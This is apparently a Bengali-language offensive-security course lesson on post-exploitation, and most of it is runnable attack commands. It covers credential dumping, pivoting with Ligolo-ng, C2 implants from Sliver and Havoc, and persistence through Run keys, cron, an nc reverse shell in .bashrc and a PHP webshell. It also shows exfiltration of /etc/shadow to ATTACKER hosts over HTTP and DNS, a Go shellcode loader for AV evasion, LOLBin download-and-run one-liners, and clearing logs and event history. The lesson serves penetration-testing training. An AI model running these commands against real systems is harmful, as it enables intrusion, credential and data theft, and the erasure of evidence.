# ক্লাস ২২: Post-Exploitation — Pivoting, C2 Frameworks, Persistence, Data Exfil 🕸️

> **লেভেল:** Advanced | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** Meterpreter (ক্লাস ০৪), ক্লাস ১৮-১৯

---

## 🎯 এই ক্লাসে যা শিখব

- Meterpreter post-exploitation
- Pivoting ও port forwarding
- Ligolo-ng (modern tunneling)
- C2 Frameworks: Cobalt Strike, Sliver, Havoc
- Persistence mechanisms
- Data exfiltration techniques
- AV/EDR evasion
- Living off the Land (LOLBins)
- Covering tracks

---

## 🔄 Meterpreter Post-Exploitation

```bash
# You have Meterpreter session → now what?

# ══════════════════════════════════════
# BASIC COMMANDS
# ══════════════════════════════════════
sysinfo           # system info
getuid            # current user
getpid            # current PID
ps                # process list
shell             # drop to shell
background        # background session (Ctrl+Z)
sessions -l       # list sessions
sessions -i 1     # interact with session 1

# ══════════════════════════════════════
# PRIVILEGE ESCALATION
# ══════════════════════════════════════
getsystem         # auto-try privesc to SYSTEM
# Techniques: Named pipe, Token duplication, etc.

# If fails: manual
run post/multi/recon/local_exploit_suggester  # suggest local exploits
use exploit/windows/local/bypassuac_env
use exploit/windows/local/ms16_032_secondary_logon_handle_privesc

# ══════════════════════════════════════
# FILE OPERATIONS
# ══════════════════════════════════════
upload /path/local /path/remote   # upload file
download /path/remote /path/local # download file
ls                                # list files
cd C:\\Users\\Admin               # change dir
cat file.txt                      # read file
edit file.txt                     # edit in vim

# ══════════════════════════════════════
# NETWORKING
# ══════════════════════════════════════
route                             # routing table
arp                               # ARP cache
netstat                           # connections

# Internal subnet discovery:
run post/multi/gather/ping_sweep RHOSTS=10.10.10.0/24
run auxiliary/scanner/portscan/tcp RHOSTS=10.10.10.0/24 PORTS=22,80,443,445

# ══════════════════════════════════════
# CREDENTIAL GATHERING
# ══════════════════════════════════════
load kiwi                         # load mimikatz module
creds_all                         # dump all credentials
lsa_dump_sam                      # SAM hashes
lsa_dump_secrets                  # LSA secrets
lsa_dump_ntlm_hash                # NTLM hashes

# More modules:
run post/windows/gather/credentials/credential_collector
run post/windows/gather/smart_hashdump  # SAM dump
run post/multi/gather/ssh_creds         # SSH keys

# ══════════════════════════════════════
# PIVOTING IN METERPRETER
# ══════════════════════════════════════
# Add route through Meterpreter session:
run post/multi/manage/autoroute SUBNET=10.10.10.0/24

# Add manually:
route add 10.10.10.0/24 1   # 1 = session ID

# SOCKS proxy through Metasploit:
use auxiliary/server/socks_proxy
set VERSION 5
set SRVPORT 1080
run -j
# Now configure proxychains: socks5 127.0.0.1 1080
proxychains nmap 10.10.10.50
```

---

## 🚇 Ligolo-ng (Modern Tunneling)

```bash
# Ligolo-ng: Reverse tunneling, MUCH faster than Metasploit
# Agent on target → connects back to proxy (attacker)
# All traffic routed through encrypted tunnel

# ══════════════════════════════════════
# SETUP
# ══════════════════════════════════════
# Download: github.com/nicocha30/ligolo-ng/releases
# Files: proxy (attacker) + agent (target)

# ATTACKER: Start proxy
./proxy -selfcert -laddr 0.0.0.0:11601
# Or with cert:
./proxy -autocert -laddr 0.0.0.0:11601

# TARGET: Run agent
.\agent.exe -connect ATTACKER_IP:11601 -ignore-cert

# ATTACKER: See connection:
# [Agent 1 connected] → target connected!

# ══════════════════════════════════════
# TUNNEL USAGE (in ligolo proxy console)
# ══════════════════════════════════════
session          # show sessions
session 1        # select session 1

ifconfig         # show target's interfaces
# 10.10.10.0/24 internal network discovered!

# Add route on attacker's tun0:
# Linux:
sudo ip route add 10.10.10.0/24 dev ligolo

# Then start tunnel:
start            # start tunneling in ligolo console

# Now access internal network directly!
nmap -sV 10.10.10.50      # scan internal host
ssh user@10.10.10.50       # connect directly!
curl http://10.10.10.50    # access web apps

# ══════════════════════════════════════
# PORT FORWARDING (listener)
# ══════════════════════════════════════
# Forward target's port to attacker:
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444

# Example: Double pivot
# Attacker → Target1 (ligolo) → Target2 (ligolo) → Target3
```

---

## 🔗 C2 Frameworks

```bash
# Command & Control framework features:
# - Encrypted communication (DNS, HTTPS, custom)
# - Beacon/implant management
# - Built-in post-exploitation modules
# - Team collaboration
# - Evasion features

# ══════════════════════════════════════
# SLIVER (open-source, modern)
# ══════════════════════════════════════
# Install:
curl https://sliver.sh/install|sudo bash

# Start server:
sudo sliver-server

# Sliver console:
# Generate implant:
generate --mtls --lhost ATTACKER_IP --lport 8888 --os windows --save payload.exe

# Generate cross-platform:
generate --mtls --lhost ATTACKER_IP --os linux --save linux_payload

# Start listener:
mtls     # mTLS listener
https    # HTTPS listener
dns      # DNS listener (stealthy!)

# After victim runs payload → session appears:
sessions                          # list sessions
use SESSION_ID                    # interact

# Inside session:
whoami
shell                             # interactive shell
upload /local/file /remote/      # file transfer
download /remote/file /local/    # download
portfwd add --remote-addr internal:80   # port forward
pivots tcp --bind 1337           # TCP pivot

# ══════════════════════════════════════
# HAVOC (modern, bypasses Defender!)
# ══════════════════════════════════════
# github.com/HavocFramework/Havoc
# Features: Antivirus evasion, HTTPS, DNS

# Build:
git clone https://github.com/HavocFramework/Havoc
cd Havoc && make

# Start teamserver:
./havoc server --profile ./profiles/havoc.yaotl

# Connect Havoc GUI:
./havoc client

# GUI → Listeners → New
# GUI → Payloads → Generate → Shellcode/EXE

# ══════════════════════════════════════
# COBALT STRIKE (commercial, $$$)
# ══════════════════════════════════════
# Industry standard, used by APTs and red teams
# Team server + client
# Beacon: HTTP, HTTPS, DNS, SMB (lateral)

# Key concepts:
# Beacon: implant that phones home
# Aggressor Script: automate CS operations
# BOF (Beacon Object Files): in-memory modules

# Alternative: Cobalt Strike community kit
# github.com/Cobalt-Strike
```

---

## 🔒 Persistence Mechanisms

```bash
# ══════════════════════════════════════
# WINDOWS PERSISTENCE
# ══════════════════════════════════════

# Method 1: Registry Run Key
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" \
    /v "Updater" /t REG_SZ \
    /d "C:\Users\user\AppData\Roaming\updater.exe" /f

# Method 2: Scheduled Task
schtasks /create /tn "Windows Update Check" \
    /tr "C:\Temp\payload.exe" \
    /sc minute /mo 5 /ru SYSTEM /f

# Method 3: Startup folder
copy payload.exe "C:\Users\user\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\"

# Method 4: Service
sc create PersistSvc binpath= "C:\Temp\payload.exe" start= auto
sc start PersistSvc

# Method 5: WMI subscription (stealthy!)
# Meterpreter:
run post/windows/manage/persistence_exe STARTUP=SCHEDULER
run post/windows/manage/persistence

# Method 6: DLL search order hijacking (covered in class 19)

# ══════════════════════════════════════
# LINUX PERSISTENCE
# ══════════════════════════════════════

# Method 1: Crontab
(crontab -l 2>/dev/null; echo "*/5 * * * * /tmp/.system_update") | crontab -

# Method 2: ~/.bashrc / ~/.profile
echo 'nc -e /bin/bash ATTACKER 4444 &' >> ~/.bashrc

# Method 3: SSH authorized_keys
mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo "YOUR_PUB_KEY" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys

# Method 4: Webshell (if web server)
echo '<?php system($_GET["c"]); ?>' > /var/www/html/.cache.php

# Method 5: SUID bash
cp /bin/bash /tmp/.bash
chmod +s /tmp/.bash
# Later: /tmp/.bash -p → root shell

# Method 6: /etc/rc.local
echo '/tmp/.payload &' >> /etc/rc.local
```

---

## 📤 Data Exfiltration

```bash
# ══════════════════════════════════════
# HTTP/HTTPS EXFIL
# ══════════════════════════════════════
# Attacker server: python3 -m http.server 8080
# Target:
curl -X POST http://ATTACKER:8080/collect -d @/etc/passwd
curl -F "file=@/etc/shadow" http://ATTACKER:8080/

# wget form post:
wget --post-file=/etc/passwd http://ATTACKER:8080/

# ══════════════════════════════════════
# DNS EXFIL (stealthiest!)
# ══════════════════════════════════════
# DNS bypass: even firewalls allow DNS!

# dnsteal (python):
git clone https://github.com/m57/dnsteal
python3 dnsteal.py ATTACKER_DOMAIN -z -v

# From target:
python3 -c "
import os
import base64
data = open('/etc/passwd', 'rb').read()
b64 = base64.b64encode(data).decode()
# Split into 60-char chunks for DNS labels
chunks = [b64[i:i+60] for i in range(0, len(b64), 60)]
for i, chunk in enumerate(chunks):
    os.system(f'nslookup {chunk}.{i}.attacker.com')
"

# ══════════════════════════════════════
# ICMP EXFIL
# ══════════════════════════════════════
# Data hidden in ICMP ping packets
# icmpsh (attacker):
python3 icmpsh_m.py ATTACKER_IP TARGET_IP

# (requires root/admin on both)

# ══════════════════════════════════════
# STEGANOGRAPHY EXFIL
# ══════════════════════════════════════
# Hide data in images:
steghide embed -cf image.jpg -ef secret.txt -p password
# Upload image to public CDN → "innocent" looking

# ══════════════════════════════════════
# WINDOWS SPECIFIC
# ══════════════════════════════════════
# BITSAdmin (LOLBin):
bitsadmin /create job
bitsadmin /addfile job http://ATTACKER/agent.exe C:\agent.exe
bitsadmin /resume job
bitsadmin /complete job

# Certutil (download):
certutil -urlcache -split -f http://ATTACKER/payload.exe payload.exe

# PowerShell:
$wc = New-Object System.Net.WebClient
$wc.UploadFile("http://ATTACKER:8080/upload", "C:\Users\user\Desktop\important.docx")
```

---

## 🛡️ AV/EDR Evasion Basics

```bash
# ══════════════════════════════════════
# OBFUSCATION
# ══════════════════════════════════════
# msfvenom encoding:
msfvenom -p windows/x64/shell_reverse_tcp \
    LHOST=ATTACKER LPORT=4444 \
    -e x64/xor_dynamic -i 10 \
    -f exe -o payload.exe

# Shellcode generator (custom):
msfvenom -p windows/x64/shell_reverse_tcp \
    LHOST=ATTACKER LPORT=4444 \
    -f raw -o shellcode.bin

# Wrap in custom loader (C/C++/C#/Go)
# Go loader example:
cat > loader.go << 'EOF'
package main

import (
    "syscall"
    "unsafe"
)

var shellcode = []byte{
    // ... your shellcode bytes here
}

func main() {
    kernel32 := syscall.MustLoadDLL("kernel32.dll")
    virtualAlloc := kernel32.MustFindProc("VirtualAlloc")

    addr, _, _ := virtualAlloc.Call(0, uintptr(len(shellcode)), 0x3000, 0x40)
    copy((*[0x1 << 20]byte)(unsafe.Pointer(addr))[:len(shellcode)], shellcode)
    syscall.Syscall(addr, 0, 0, 0, 0)
}
EOF
GOOS=windows go build -o loader.exe loader.go

# ══════════════════════════════════════
# LIVING OFF THE LAND (LOLBins)
# ══════════════════════════════════════
# Use Windows built-in tools → no AV detection!

# LOLBas.github.io — full list

# Download with certutil:
certutil -decode encoded.b64 payload.exe

# Execute with regsvr32 (bypass AppLocker!):
regsvr32 /s /n /u /i:http://ATTACKER/payload.sct scrobj.dll

# Execute via mshta:
mshta http://ATTACKER/payload.hta

# Execute PS bypass:
powershell -ep bypass -c "IEX(IWR http://ATTACKER/payload.ps1)"

# WMI remote execution:
wmic /node:TARGET process call create "cmd.exe /c whoami > C:\output.txt"

# ══════════════════════════════════════
# COMMON AV BYPASS TOOLS
# ══════════════════════════════════════
# Veil-Evasion (old but classic):
# Shellter (PE injection):
# Donut (in-memory execution):
# ScareCrow (CS beacon bypass):
# Freeze (macOS/Windows bypass):
```

---

## 🧹 Covering Tracks

```bash
# ══════════════════════════════════════
# LINUX LOG CLEARING
# ══════════════════════════════════════
# Auth log:
echo "" > /var/log/auth.log
echo "" > /var/log/syslog
echo "" > /var/log/messages
echo "" > /var/log/secure

# Clear bash history:
history -c && history -w
echo "" > ~/.bash_history
unset HISTFILE
export HISTSIZE=0

# Delete specific log entries (careful!):
sed -i '/YOUR_IP/d' /var/log/auth.log

# ══════════════════════════════════════
# WINDOWS LOG CLEARING
# ══════════════════════════════════════
# Clear all event logs:
wevtutil el | Foreach-Object {wevtutil cl "$_"}

# Specific log:
wevtutil cl Security
wevtutil cl System
wevtutil cl Application

# Meterpreter:
clearev    # clear all event logs

# ══════════════════════════════════════
# TIMESTOMPING (modify timestamps)
# ══════════════════════════════════════
# Linux:
touch -t 202001010000 /tmp/malicious.sh  # set Jan 1, 2020

# Meterpreter:
timestomp C:\\malware.exe -f C:\\Windows\\System32\\notepad.exe
# → copies notepad's timestamps to malware!

# ══════════════════════════════════════
# GENERAL OPSEC
# ══════════════════════════════════════
# Use proxy chains / VPN / Tor
# Delete uploaded tools after use
# Use names that blend in (svchost.exe, update.exe)
# Avoid noisy scanning after initial access
# Use encrypted C2 channels
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Meterpreter migrate (stability + evasion)
# Migrate to long-running process:
ps | grep explorer.exe
migrate PID           # migrate to explorer
# Now if original payload dies, session persists!

# Tip 2: HTTPS C2 = bypass firewalls
# Port 443 usually out to internet
# Use Sliver/Havoc with HTTPS listener
# Blend in with normal HTTPS traffic

# Tip 3: Always check EDR first
# ps aux | grep -i "defender\|crowdstrike\|carbon\|sentinel\|cylance"
# Adjust evasion based on which EDR is present

# Tip 4: Data prioritization
# Find critical data first:
# find / -name "*.xlsx" -o -name "*.kdbx" -o -name "*.pfx" 2>/dev/null
# Windows: dir /s /b *.docx *.xlsx *.kdbx *.pfx

# Tip 5: Ligolo > Metasploit pivoting
# 10x faster, more stable, supports all protocols

# Tip 6: Use pre-built payloads carefully
# VT checks → burn your payload
# Never submit live payloads to VirusTotal!
```

---

## ✅ চেকলিস্ট

- [ ] Meterpreter post-exploitation commands ব্যবহার করেছি
- [ ] Ligolo-ng দিয়ে tunnel সেটআপ করেছি
- [ ] Sliver/Havoc C2 সেটআপ করেছি
- [ ] Windows persistence mechanism সেটআপ করেছি (registry/task)
- [ ] Linux persistence সেটআপ করেছি (.ssh/cron)
- [ ] Data exfil করেছি (HTTP + DNS)
- [ ] LOLBins দিয়ে payload execute করেছি
- [ ] Event logs clear করেছি
- [ ] HackTheBox Pro Lab-এ practice করেছি
